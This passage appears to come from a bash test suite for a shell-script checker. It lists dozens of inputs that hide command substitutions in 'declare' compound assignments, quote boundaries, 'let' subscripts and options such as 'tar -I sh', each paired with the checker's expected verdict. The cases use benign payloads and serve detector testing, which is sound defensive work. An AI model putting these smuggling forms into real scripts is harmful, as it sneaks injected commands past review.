dc dc_za $'declare -a '"'"$'a=(x $'"'"$'$@'"'"$'(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'an empty $@ between $ and ('
dc dc_zb $'de$*clare -a '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'an empty $* inside the builtin name'
dc dc_zc $'for v in '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'; do declare -a "$v"; done\n' caught 'compound assignment' 'the value before the builtin on the line (loop)'
dc dc_zd $'w() { declare -a "$1"; }
w '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'a function wrapper: builtin and value on different lines'
dc dc_ze $'shopt -s expand_aliases; alias d=declare
d -a '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'an alias: builtin and value on different lines'
dc dc_zf $'d -a a=\\(x\\ \\$\\(/usr/bin/touch mk\\)\\)\n' caught 'compound assignment' 'escaped compound value with no builtin word on the line'
dc dc_zg $'for v in '"'"$'a=(1 2)'"'"$' '"'"$'b=(3)'"'"$'; do declare -a "$v"; done
ll='"'"$'ls -l'"'"$'\n' ok - 'control: quoted compound values with no opener, a plain assignment with no compound value (was an alias; aliases are refused here, cache#433)'
dc dc_zh $'for v in "a=("'"'"$'$(/usr/bin/touch mk)'"'"$'")"; do declare -a "$v"; done\n' caught 'compound assignment' 'the opener split across two quote segments, the builtin after the value'
dc dc_zi $'f(){ declare -a "$1"; }
f "a=("'"'"$'$(/usr/bin/touch mk)'"'"$'")"\n' caught 'compound assignment' 'split segments, function wrapper'
dc dc_zj $'alias d=declare
d -a "a=("'"'"$'$(/usr/bin/touch mk)'"'"$'")"\n' caught 'compound assignment' 'split segments, alias'
dc dc_zk $'alias d=declare
d -a a='"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' '= outside the quote and ( inside it, alias'
dc dc_zl $'x=\\'"'"$'; for v in '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'; do declare -a "$v"; done\n' caught 'compound assignment' 'an escaped quote earlier on the line misaligns the quote pairing, loop'
dc dc_zm $'w() { declare -a "$1"; }
x=\\'"'"$'; w '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'escaped quote earlier, function wrapper'
dc dc_zn $'alias d=declare
d -a a="(x \\$(/usr/bin/touch mk))"\n' caught 'compound assignment' 'double-quoted value after = with an escaped $, alias'
dc dc_zo $'arr=(a "b c")\nv=$(date +%s)
x=\\'"'"$'; echo "$x"\n' ok - 'control: a plain unquoted-name array assignment, a substitution on its own line and an escaped quote on another line'
dc dc_zp $'alias d=declare
d -a a=$e'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'alias: an expansion between = and a quoted ('
dc dc_zq $'w() { declare -a "$1"; }
w a=${e}'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'function wrapper: ${e} between = and a quoted ('
dc dc_zr $'alias d=declare
d -a a=${e}\\(x\\ \\$\\(/usr/bin/touch mk\\)\\)\n' caught 'compound assignment' 'alias: ${e} then an escaped compound value'
dc dc_zs $'alias d=declare
d -a a=$(true)'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'alias: a substitution between = and ('
dc dc_zt $'for v in '"'"$'a'"'"$'{=,}'"'"$'(x $(/usr/bin/touch mk))'"'"$'; do declare -a "$v"; done\n' caught 'compound assignment' 'brace expansion builds the ='
dc dc_zu $'f(){ declare -a "$1"; }
f '"'"$'a'"'"$'{=,}'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'brace expansion, function wrapper'
dc dc_zv $'for v in a{=,}\\(x\\ \\$\\(/usr/bin/touch\\ mk\\)\\); do declare -a "$v"; done\n' caught 'compound assignment' 'brace expansion, escaped value'
dc dc_zw $'for v in '"'"$'a='"'"$'${@}'"'"$'(x $(/usr/bin/touch mk))'"'"$'; do declare -a "$v"; done\n' caught 'compound assignment' 'an empty ${@} between = and ('
dc dc_zx $'for v in '"'"$'a='"'"$'${HOME:0:0}'"'"$'(x $(/usr/bin/touch mk))'"'"$'; do declare -a "$v"; done\n' caught 'compound assignment' 'an always-empty ${HOME:0:0} between = and ('
dc dc_zy $'alias d=declare
d -a a=$e
x=${e}'"'"$'plain'"'"$'\n' caught 'shell aliases' 'an expansion after =, no ( and no opener: refused for the alias that sets it up (aliases are refused here, cache#433)'
dc dc_zz $'for v in a=; do declare -a "$v"'"'"$'(x $(/usr/bin/touch mk))'"'"$'; done\n' caught 'compound assignment' 'the NAME= part in a variable, the quoted value literal on the same line'
dc dc_zza $'n=a=
declare -a "$n"'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'the NAME= part in a variable on an earlier line'
dc dc_zzb $'w() { declare -a "$1$2"; }
w '"'"$'a='"'"$' '"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'the function wrapper joins two literal words'
dc dc_zzc $'w() { declare -a "a=$1"; }
w '"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'the = is inside the builtin string, the value arrives as a word'
dc dc_zze $'echo "plain text (${x}) here"
v=$(date +%s)\n' ok - 'control: a quoted ( then a simple ${x} is a message: a simple expansion can be empty and is not an opener'
dc dc_zzf $'n=a=
dec""lare -a "$n"'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'the builtin word hidden by an empty quote pair, NAME= in a variable'
dc dc_zzg $'n=a=
de\\clare -a "$n"'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'the builtin word hidden by a backslash'
dc dc_zzh $'n=a=
f() { dec'"'"$''"'"$'lare -ga "$@"; }
f "$n"'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'a hidden builtin word in a wrapper'
dc dc_zzi $'n=a=
d=dec; ${d}lare -a "$n"'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'a builtin name built from a variable, the opener literal'
dc dc_zzj $'n=a=
a=("$n"'"'"$'(x$(/usr/bin/touch mk))'"'"$')
declare -a "${a[0]}"\n' caught 'compound assignment' 'a plain NAME=( word that carries a quoted element reaching the builtin'
dc dc_zzk $'n=a=
a=(\\$'"'"$'z\\'"'"$' "$n"'"'"$'(x $(/usr/bin/touch mk))'"'"$')
declare -a "${a[1]}"\n' caught 'compound assignment' 'an escaped $ before a quote is not an ANSI-C quote'
dc dc_zzl $'n=a=
declare -a "$n"$'"'"$'(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'an ANSI-C prefix leaves a $ before the ('
dc dc_zzm $'n=a=
declare -a "$n"$"(x \\$(/usr/bin/touch mk))"\n' caught 'compound assignment' 'a locale $" prefix leaves a $ before the ('
dc dc_zzn $'a=("one two" '"'"$'three (4)'"'"$')
x=$'"'"$'\\n'"'"$'
echo "${a[@]}" $x\n' ok - 'control: plain array with quoted elements, an ANSI-C newline, a quoted ( with no opener'
dc dc_zzo $'shopt -s expand_aliases; alias d=declare
x="$(printf '"'"$'"'"'"$')"; d -a '"'"$'a=(x $(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'a quote inside a nested substitution upsets the word splitter'
dc dc_zzp $'w() { declare -a "a=$1$2"; }
w '"'"$'(x '"'"$' '"'"$'$(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'fragments of one compound value in separate words: the opener fragment is quoted data'
dc dc_zzq $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' '"'"$'`/usr/bin/touch mk`)'"'"$'\n' caught 'compound assignment' 'fragments, a backtick opener in single quotes'
dc dc_zzr $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' '"'"$'<(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'fragments, a process-substitution opener in single quotes'
dc dc_zzs $'a='"'"$'a=('"'"$'
b='"'"$'$(/usr/bin/touch mk))'"'"$'
declare -a "$a$b"\n' caught 'compound assignment' 'fragments held in two variables, the opener fragment in single quotes'
dc dc_zzt $'e=
declare -a '"'"$'a=(x $'"'"$'$e'"'"$'(/usr/bin/touch mk))'"'"$'\n' caught 'compound assignment' 'an expansion that can be empty between the literal $ and ('
dc dc_zzu $'x='"'"$'plain data'"'"$'
y='"'"$'cost: 5 (approx)'"'"$'
echo "$x $y"\n' ok - 'control: single-quoted data with no opener'
dc dc_zzv $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' '"'"$'$'"'"$'"(printf audit))"\n' caught 'compound assignment' 'round 9: an opener built across quote segments, $ in single quotes'
dc dc_zzw $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' \\$\\(printf\\ audit\\)\\)\n' caught 'compound assignment' 'round 9: an escaped opener as an argument word'
dc dc_zzx $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' "<(printf audit))"\n' caught 'compound assignment' 'round 9: a double-quoted <( is data'
dc dc_zzy $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' ">(printf audit))"\n' caught 'compound assignment' 'round 9: a double-quoted >( is data'
dc dc_zzz $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' '"'"$'<'"'"$'"(printf audit))"\n' caught 'compound assignment' 'round 9: <( split across quote segments'
dc dc_zzza $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' '"'"$'$'"'"$'"{y})"\n' caught 'compound assignment' 'round 9: ${ split across quote segments'
dc dc_zzzb $'set --
declare -a '"'"$'a=(x $'"'"$'$1'"'"$'(printf audit))'"'"$'\n' caught 'quote-segment boundary' 'round 9: a possibly-empty positional between $ and ('
dc dc_zzzc $'w() { declare -a "a=$1$2"; }
x="$(printf '"'"$'"'"'"$')"; w '"'"$'$(printf marker)'"'"$'\n' caught 'compound assignment' 'round 9: a nested-quote line leaves the splitter uncertain, quoted data still refused'
dc dc_zzzd $'echo "$(date)" "${x:-y}" "a$(b)c" "$1" "${name}" '"'"$'plain'"'"$'
v="$(dirname "$0")"\n' ok - 'control: live substitutions in double quotes and unquoted, simple expansions, plain single-quoted data'
bd() { local d; d=$(crr "$1" "${H}$2"); expm "$3" "$d" "$4" "dollar at a quote-segment boundary: $5"; }
bd bd_a $'w() { declare -a "a=$1$2"; }
w '"'"$'('"'"$' '"'"$'$'"'"$'"(printf x))"\n' caught 'quote-segment boundary' '$ closes a single-quoted segment, ( opens a double-quoted one'
bd bd_b $'e=
w() { declare -a "a=$1$2"; }
w '"'"$'$'"'"$'${e:-}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'an empty-producing ${e:-} between the literal $ and ('
bd bd_c $'set --
w() { declare -a "a=$1$2"; }
w '"'"$'$'"'"$'${1}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a ${1} between the literal $ and ('
bd bd_d $'w() { declare -a "a=$1$2"; }
w '"'"$'$'"'"$'$(true)'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a $(true) between the literal $ and ('
bd bd_e $'w() { declare -a "a=$1$2"; }
w '"'"$'$'"'"$'$e'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a $e between the literal $ and ('
bd bd_f $'w() { declare -a "a=$1$2"; }
w '"'"$'<'"'"$'${e:-}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a process-substitution fragment, < then an expansion then ('
bd bd_g $'w() { declare -a "a=$1$2"; }
x="$(printf '"'"$'"'"'"$')"; w '"'"$'$'"'"$'"(printf x)"\n' caught 'quote-segment boundary' 'a nested-quote line: the raw line is still scanned'
bd bd_h $'w() { declare -a "a=$1$2"; }
w '"'"$'$'"'"$'"{y}"\n' caught 'quote-segment boundary' '$ then a quote boundary then {'
bd bd_i $'w() { declare -a "a=$1$2"; }
w $"(printf x)"\n' caught 'quote-segment boundary' 'a locale-quote $" before ('
bd bd_j $'echo "$(date)" "${x}" "$1" "${x:-y}"
printf '"'"$'%s\\n'"'"$' '"'"$'{print $1}'"'"$' '"'"$'a $5 b'"'"$'
v=$(cmd)\n' ok - 'control: live substitutions, simple expansions, $1 and $5 in single-quoted text, no quote-segment boundary'
bd bd_k $'# the $(cmd) form and ${x} and "$(y)" are fine in a comment
echo ok\n' ok - 'control: a comment line with ordinary substitution text'
bd bd_l $'cat <<'"'"$'EOF'"'"$' >/dev/null
price $5, ${x}, "$(y)" and a $1}
EOF
echo ok\n' ok - 'control: a quoted-heredoc body with ordinary text that never runs'
bd bd_m $'# note: '"'"$'$'"'"$'"(printf x)" is what to avoid
echo ok\n' caught 'quote-segment boundary' 'by design a comment line holding the boundary form is refused, like every raw-line rule (a line-bound waiver clears it)'
bd bd_n $'cat <<'"'"$'EOF'"'"$' >/dev/null
'"'"$'$'"'"$'"(printf x)"
EOF
echo ok\n' caught 'quote-segment boundary' 'by design a heredoc body holding the boundary form is refused (a line-bound waiver clears it)'
bd bd_o $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'${e:-${f:-}}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'nested braces in the expansion between the literal $ and ('
bd bd_p $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'${e:+${f}}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'nested braces with a + operator'
bd bd_q $'w() { declare -a "a=($1)"; }
w '"'"$'<'"'"$'${e:-${f:-}}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a < fragment, nested braces'
bd bd_r $'w() { declare -a "a=($1)"; }
w '"'"$'>'"'"$'${e:-${f:-}}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a > fragment, nested braces'
bd bd_s $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$( (true) )'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a command substitution holding a subshell'
bd bd_t $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$(printf '"'"$')'"'"$')'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a command substitution holding a quoted delimiter'
bd bd_u $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$(printf ")")'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a command substitution holding a double-quoted delimiter'
bd bd_v $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'${e:-'"'"$'}'"'"$'}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a brace expansion holding a quoted delimiter'
bd bd_w $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$((0))'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'an arithmetic expansion between'
bd bd_x $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$[0]'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a bracket arithmetic expansion between'
bd bd_y $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$!'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'the special parameter $! between'
bd bd_z $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$-'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'the special parameter $- between'
bd bd_za $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$$'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'the special parameter $$ between'
bd bd_zb $'w() { declare -a "a=($1)"; }
x="$(printf '"'"$'"'"'"$')"; w '"'"$'$'"'"$'$!'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a nested-quote line, $! between'
bd bd_zc $'w() { declare -a "a=($1)"; }
x="$(printf '"'"$'"'"'"$')"; w '"'"$'$'"'"$'$[0]'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a nested-quote line, $[0] between'
bd bd_zd $'w() { declare -a "a=($1)"; }
x="$(printf '"'"$'"'"'"$')"; w '"'"$'$'"'"$'${e:-${f:-}}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a nested-quote line, nested braces between'
bd bd_ze $'w() { declare -a "a=($1)"; }
w "$(date)" "${e:-${f:-}}" "$(printf x)" "$((1+2))" "$[3]" "$!" "$-" "$$"\n' ok - 'control: live expansions of every form in double quotes are not boundaries'
bd bd_zf $'w() { declare -a "a=($1)"; }
w ${e:-'"'"$'$(printf x)'"'"$'}\n' caught 'compound assignment' 'quoted opener data inside an expansion is still inspected (the earlier refusal is kept)'
bd bd_zg $'w() { declare -a "a=($1)"; }
echo $(w '"'"$'$'"'"$'${e:-${f:-}}'"'"$'(printf x)'"'"$')\n' caught 'quote-segment boundary' 'a boundary inside a command substitution is still inspected'
bd bd_zh $'w() { declare -a "a=($1)"; }
w $(printf '"'"$'%s'"'"$' '"'"$'$'"'"$'${e:-${f:-}}'"'"$'(printf x)'"'"$')\n' caught 'quote-segment boundary' 'a boundary inside a command substitution with quotes'
bd bd_zi $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'${e+${f:-{}}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a bare { inside a brace expansion is literal'
bd bd_zj $'w() { declare -a "a=($1)"; }
w '"'"$'<'"'"$'${e+${f:-{}}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'the same after a < fragment'
bd bd_zk $'w() { declare -a "a=($1)"; }
w '"'"$'>'"'"$'${e+${f:-{}}'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'the same after a > fragment'
bd bd_zl $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$(printf %s ${e+)})'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a ) inside a nested brace expansion is literal'
bd bd_zm $'w() { declare -a "a=($1)"; }
w '"'"$'<'"'"$'$(printf %s ${e+)})'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'the same after a < fragment'
bd bd_zn $'w() { declare -a "a=($1)"; }
w '"'"$'>'"'"$'$(printf %s ${e+)})'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'the same after a > fragment'
bd bd_zo $'# '"'"$'<$!('"'"$'
echo ok\n' caught 'quote-segment boundary' 'a special parameter in single quotes inside a comment'
bd bd_zp $'cat <<'"'"$'EOF'"'"$' >/dev/null
'"'"$'<$!('"'"$'
EOF
echo ok\n' caught 'quote-segment boundary' 'a special parameter in single quotes inside a heredoc body'
bd bd_zq $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'${e:-${f
echo ok\n' caught 'quote-segment boundary' 'an unterminated expansion is refused (fail closed)'
bd bd_zr $'echo '"'"$'<$[0]('"'"$'\n' caught 'quote-segment boundary' 'bracket arithmetic inside single quotes'
bd bd_zs $'# '"'"$'<$[0]('"'"$'
echo ok\n' caught 'quote-segment boundary' 'bracket arithmetic inside single quotes in a comment'
bd bd_zt $'cat <<'"'"$'EOF'"'"$' >/dev/null
'"'"$'<$[0]('"'"$'
EOF
echo ok\n' caught 'quote-segment boundary' 'bracket arithmetic inside single quotes in a heredoc body'
bd bd_zu $'# $(echo '"'"$'$'"'"$'${e:-${f:-}}(true))
echo ok\n' caught 'quote-segment boundary' 'a boundary before a bare ( inside a command substitution'
bd bd_zv $'echo "$(printf '"'"$'"'"'"$')"${e}\n' caught 'compound assignment' 'an earlier refusal is kept: a uncertain quote pattern next to an expansion'
bd bd_zw $'# $(printf \\$(x))
echo ok\n' caught 'compound assignment' 'an earlier refusal is kept: an escaped opener behind a bare ('
bd bd_zx $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$(# )
:)'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a comment inside a command substitution makes its closer uncertain'
bd bd_zy $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$(true;# )
true)'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a comment after a ; inside a command substitution'
bd bd_zz $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$(true|# )
true)'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a comment after a | inside a command substitution'
bd bd_zza $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'$(true&&# )
true)'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a comment after && inside a command substitution'
bd bd_zzb $'echo '"'"$'<'"'"$'$[a[0]]'"'"$'('"'"$'\n' caught 'quote-segment boundary' 'nested brackets inside $[ ]'
bd bd_zzc $'echo '"'"$'<$[1+$[0]]('"'"$'\n' caught 'quote-segment boundary' 'a nested $[ ] in single quotes'
bd bd_zzd $'echo '"'"$'$'"'"$'$[a[0]]'"'"$'('"'"$'\n' caught 'quote-segment boundary' 'nested brackets, a $ prefix'
bd bd_zze $'echo '"'"$'>'"'"$'$[a[0]]'"'"$'('"'"$'\n' caught 'quote-segment boundary' 'nested brackets, a > prefix'
bd bd_zzf $'w() { declare -a "a=($1)"; }
w '"'"$'$'"'"$'`true`'"'"$'(printf x)'"'"$'\n' caught 'quote-segment boundary' 'a backtick substitution is a gap'
bd bd_zzg $'# $$((0))(
echo ok\n' caught 'quote-segment boundary' 'a $$ before an arithmetic expansion and ('
bd bd_zzh $'# $${x:-${y:-}}(
echo ok\n' caught 'quote-segment boundary' 'a $$ before a brace expansion and ('
bd bd_zzi $'# '"'"$'<'"'"$'$(case x in x) :;; esac)'"'"$'(x)'"'"$'
echo ok\n' caught 'quote-segment boundary' 'a case-arm ) inside a command substitution in a comment'
bd bd_zzj $'cat <<'"'"$'EOF'"'"$' >/dev/null
'"'"$'<'"'"$'$(case x in x) :;; esac)'"'"$'(x)'"'"$'
EOF
echo ok\n' caught 'quote-segment boundary' 'a case-arm ) inside a command substitution in a heredoc body'
bd bd_zzk $'echo '"'"$'<$[a[b[0]]](x)'"'"$'\n' caught 'quote-segment boundary' 'deeply nested brackets inside single quotes'
bd bd_zzl $'echo '"'"$'<$[1+$[1+$[0]]](x)'"'"$'\n' caught 'quote-segment boundary' 'nested $[ ] three deep inside single quotes'
bd bd_zzm $'echo '"'"$'<$["]"](x)'"'"$'\n' caught 'quote-segment boundary' 'a quoted ] inside $[ ] is uncertain'
bd bd_zzn $'# '"'"$'<$[a[b[0]]](x)'"'"$'
echo ok\n' caught 'quote-segment boundary' 'deep brackets in a comment'
bd bd_zzo $'cat <<'"'"$'EOF'"'"$' >/dev/null
'"'"$'<$[a[b[0]]](x)'"'"$'
EOF
echo ok\n' caught 'quote-segment boundary' 'deep brackets in a heredoc body'
bd bd_zzp $'echo '"'"$'<$[1+$[1+$[0]]]('"'"$'\n' caught 'quote-segment boundary' 'unbalanced-looking nested $[ ] then ('
bd bd_zzq $'echo "<$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a$a>"
echo ok\n' ok - 'control: 28 adjacent simple expansions must scan in linear time and are not a boundary'
bd bd_zzr $'echo <$(echo '"'"$'<$!(x)'"'"$')z\n' caught 'quote-segment boundary' 'a boundary inside a quoted span inside an expansion (the outer candidate fails first)'
bd bd_zzs $'echo <$(echo '"'"$'<$[0](x)'"'"$')z\n' caught 'quote-segment boundary' 'a $[ ] boundary inside a quoted span inside an expansion'
bd bd_zzt $'# <${x:-<'"'"$''"'"$'{}
echo ok\n' caught 'quote-segment boundary' 'a quote-only boundary inside a brace expansion in a comment'
bd bd_zzu $'# <$(echo <'"'"$''"'"$'{)
echo ok\n' caught 'quote-segment boundary' 'a quote-only boundary inside a command substitution in a comment'
bd bd_zzv $'# <`echo <'"'"$''"'"$'{`
echo ok\n' caught 'quote-segment boundary' 'a quote-only boundary inside a backtick span in a comment'
bd bd_zzw $'cat <<'"'"$'EOF'"'"$' >/dev/null
<${x:-<'"'"$''"'"$'{}
EOF
echo ok\n' caught 'quote-segment boundary' 'the brace-expansion form in a heredoc body'
bd bd_zzy $'# <"${x:-"${y:-"}"}"}'"'"$'(x)
echo ok\n' caught 'quote-segment boundary' 'a nested expansion inside double quotes inside an expansion: the end is uncertain'
bd bd_zzz $'# <"${x:-$'"'"$'\\'"'"$'}'"'"$'}'"'"$'(x)
echo ok\n' caught 'quote-segment boundary' 'an ANSI-C quote with an escaped quote inside an expansion'
bd bd_zzza $'echo '"'"$'<$(printf "%s" "$(printf ")")")(x)'"'"$'\n' caught 'quote-segment boundary' 'a nested quoted substitution inside a command substitution'
# the boundary scan must stay linear on deeply nested input (Codex seats A and B, PR 459 round 7): each case builds its line in python and asserts the scan of one line takes under 2 seconds
tmscan() { # tmscan LABEL PYEXPR : PYEXPR builds the line; the judge's dollar_boundary must finish in time and refuse nothing
  local label="$1" out rc=0
  out=$(timeout 60 python3 -I - "$2" <<'PY' 2>&1
import importlib.util, sys, time
spec = importlib.util.spec_from_file_location("j", "bin/chain-test-signers.py"); j = importlib.util.module_from_spec(spec); spec.loader.exec_module(j)
line = eval(sys.argv[1])
t0 = time.time(); r = j.dollar_boundary(line); dt = time.time() - t0
print("%.2f %s" % (dt, r))
PY
  ) || rc=$?
  if [ "$rc" = 0 ] && awk -v o="$out" 'BEGIN{split(o,a," "); exit !(a[1] < 2.0)}'; then pass=$((pass + 1)); echo "ok   linear scan: $label ($out)"
  else failn=$((failn + 1)); echo "FAIL linear scan: $label -> rc=$rc ${out:0:200}"; fi
}
tmscan "16000 nested command substitutions after <" '"# " + "<$(" * 16000 + "x" + ")x" * 16000'
tmscan "16000 nested brace expansions after <" '"# " + "<${x:-" * 16000 + "}" * 16000 + "z"'
tmscan "16000 nested arithmetic brackets after <" '"# " + "<$[" * 16000 + "x" + "]" * 16000'
tmscan "64000 braces in a comment" '"# " + "{" * 64000'
tmscan "16000 escaped backticks after <" '"# " + ("<" + chr(92) + "`") * 16000 + "`z"'
tmscan "16000 dollar pairs after a nested substitution" '"echo \"$(true)\" " + "$$a " * 16000'
sb sb_dj $'let '"'"$'b[$'"'"$'\\('"'"$'/usr/bin/touch mk)]=1'"'"$'\n' caught 'holds a substitution' 'a backslash splits the opener inside a let subscript'
sb sb_dk $'declare -i x='"'"$'b[$'"'"$'\\('"'"$'/usr/bin/touch mk)]'"'"$'\n' caught 'holds a substitution' 'the same in a declare -i value'
dl sb_w1 'echo "x[${y}]"' '[D("echo \"x[${y}]\"")]' ok -
dl sb_w2 'echo "x[${y}]"' '[]' caught 'holds a substitution'
# the waiver: the existing line-bound deny exception mechanism, nothing new
dl cl_w1 'x="\na"' '[D("a\"")]' ok -
dl cl_w2 'x="\na"' '[]' caught 'closes a multi-line'
dl cl_w3 'x="\na"\ny=1' '[D("y=1")]' caught 'closes a multi-line'
dl cl_w4 'x="\na"' '[D("a\"", 2)]' caught 'count'


# ---- PR 1b: a command-level deny finding on a command that spans several physical lines has NO waivable line
dl lc_a 'foo x \\\n  archive/vi' '[D("foo x \\")]' caught 'by a path'
dl lc_b 'tar \\\n -I sh x f' '[D("tar \\")]' caught 'program-running option' '["tar"]'
dl lc_c 'foo archive/vi \\\n  x' '[D("foo archive/vi \\")]' caught 'by a path'
dl lc_d 'echo a \\\n  git status' '[D("  git status")]' ok -
dl lc_e 'foo archive/vi' '[D("foo archive/vi")]' ok -
dl lc_f 'echo \\\n  $(foo archive/vi)' '[D("echo \\")]' caught 'by a path'
dl lc_g 'echo \\\n  $(foo archive/vi)' '[D("  $(foo archive/vi)")]' caught 'by a path'
dl lc_h 'find . \\\n -exec dist/sed {} +' '[D("find . \\")]' caught 'program-running option' '["find"]'
dl lc_i 'cat <<"EOF"\nline \\\ngit x\nEOF' '[D("git x")]' ok -   # a quoted delimiter: the backslash is data, the lines stay apart (an unquoted body that ends in a backslash is refused)
dl lc_ia 'cat <<EOF\nline \\\ngit x\nEOF' '[D("git x")]' caught 'heredoc body line'
dl lc_j 'git status \\\n  archive/vi' '[D("git status \\")]' caught 'by a path'
dl lc_k 'git status \\\n  b' '[D("git status \\")]' ok -
dl lc_l 'tar -I sh x f' '[D("tar -I sh x f")]' ok - '["tar"]'
dl lc_m '# git is only documented here' '[]' caught "'git'"
dl lc_n '# git is only documented here' '[D("# git is only documented here")]' ok -
dl lc_o 'git -c core.sshCommand=x \\\n  fetch' '[D("git -c core.sshCommand=x \\")]' caught 'program-running option' '["git"]'
cat > "$FXDIR/FXD_1" <<'FXEOF'
rows["bin/c.sh"]["exceptions"]=[D("curl a")]
FXEOF
FXD_1=$(cat "$FXDIR/FXD_1")
d=$(crf cr_d '#!/usr/bin/env bash\ncurl a\necho b\r\n'); edit_spec "$d" "$DEF""$FXD_1"; expm caught "$d" 'carriage return' "line-bound: a valid ASCII entry with a CR on another line of the script: no waiver applies"
cat > "$work/loadcr.py" <<'PY'
import importlib.util, os, sys
spec = importlib.util.spec_from_file_location("cts", os.environ["CHAIN_ROOT"] + "/bin/chain-test-signers.py"); cts = importlib.util.module_from_spec(spec); spec.loader.exec_module(cts)
rows, errs, _ = cts.load_scripts(sys.argv[1])
print("; ".join(errs) or "ok"); sys.exit(1 if errs else 0)
PY
d=$(crf cr_e '#!/usr/bin/env bash\necho a\r\n'); out=$(python3 "$work/loadcr.py" "$d" 2>&1) && { failn=$((failn + 1)); echo "FAIL line-bound: load_scripts (the records judge's path) accepts a script with a CR"; } || { grep -q 'carriage return' <<< "$out" && { pass=$((pass + 1)); echo "ok   line-bound: load_scripts alone rejects a script with a CR (caught: ${out:0:100})"; } || { failn=$((failn + 1)); echo "FAIL line-bound: load_scripts CR -> ${out:0:200}"; }; }

# ---- the named secrets of Release (rule 56: only Release holds a stored secret; advisor 0386 J, the corrected binding list) ----------------------------
